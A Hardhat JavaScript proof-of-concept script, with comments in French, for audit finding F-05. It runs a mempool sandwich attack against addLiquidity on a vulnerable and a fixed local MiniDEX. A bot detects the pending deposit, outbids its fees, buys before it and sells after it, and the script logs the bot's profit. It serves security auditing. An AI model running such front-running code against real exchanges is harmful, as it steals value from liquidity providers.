// Preuve de l'audit manuel (F-05) : sandwich autour de addLiquidity (local uniquement)
// MiniDEXSecure est corrigé : son dépôt doit être annulé et le bot doit perdre de l'argent.
// Sortie obtenue avant la correction : audit/avant-correction/preuve-addLiquidity.txt
// Lancer : npx hardhat run audit/preuve-addLiquidity.js
const { ethers } = require("hardhat");
const m = require("../scripts/utils/mempool");

const eth = ethers.parseEther;

async function attack(name) {
  const [owner, , bot] = await ethers.getSigners();
  const names = { [owner.address.toLowerCase()]: "OWNER", [bot.address.toLowerCase()]: "BOT" };
  const token = await ethers.deployContract("MockToken");
  const dex = await ethers.deployContract(name, [await token.getAddress()]);
  await token.mint(owner.address, eth("200000"));
  await token.approve(dex, ethers.MaxUint256);
  const { timestamp } = await ethers.provider.getBlock("latest");
  const isSecure = name === "MiniDEXSecure";
  // Paramètres ajoutés par la correction : minimum de jetons, puis deadline
  const limits = (minTokenAmount) => (isSecure ? [minTokenAmount, timestamp + 300] : []);
  await dex.addLiquidity(eth("100000"), ...limits(eth("100000")), { value: eth("100") });
  await token.connect(bot).approve(dex, ethers.MaxUint256);

  const protection = isSecure ? [1, timestamp + 300] : [];
  const botBefore = await ethers.provider.getBalance(bot);
  const ownerTokensBefore = await token.balanceOf(owner);

  await m.stopMining();
  try {
    // Le propriétaire ajoute 50 ETH et pense déposer 50 000 jetons
    // Avec la correction, il accepte au moins 49 500 jetons (tolérance de 1 %)
    await dex.addLiquidity(eth("50000"), ...limits(eth("49500")), {
      value: eth("50"),
      maxPriorityFeePerGas: ethers.parseUnits("2", "gwei"),
      maxFeePerGas: ethers.parseUnits("100", "gwei"),
      gasLimit: 200000n,
    });

    // Le bot voit le dépôt, achète avant et revend après
    const { tx } = await m.findPendingCall(bot, dex, "addLiquidity");
    const fees = m.feesToOutbid(tx);
    const bought = await dex.getAmountOut(eth("20"), eth("100"), eth("100000"));
    const nonce = await ethers.provider.getTransactionCount(bot.address, "pending");
    await dex.connect(bot).swapEthForToken(...protection, { ...fees, value: eth("20"), nonce });
    await dex.connect(bot).swapTokenForEth(bought, ...protection, {
      ...fees,
      maxPriorityFeePerGas: m.getPriority(tx) / 2n,
      nonce: nonce + 1,
    });
    await m.mineBlock();
    console.log(`\n=== ${name} ===`);
    await m.printBlock(dex, names);
  } finally {
    await m.restoreMining();
  }

  const deposited = ownerTokensBefore - (await token.balanceOf(owner));
  const profit = (await ethers.provider.getBalance(bot)) - botBefore;
  console.log(`Jetons déposés par le propriétaire : ${ethers.formatEther(deposited)} (prévu : 50000.0)`);
  console.log(`Bilan du bot, gas compris, hors approve : ${m.ether(profit)}`);
}

async function main() {
  await m.checkLocalNetwork();
  await attack("MiniDEXVulnerable");
  await attack("MiniDEXSecure");
}

main().catch((error) => {
  console.error(error);
  process.exitCode = 1;
});
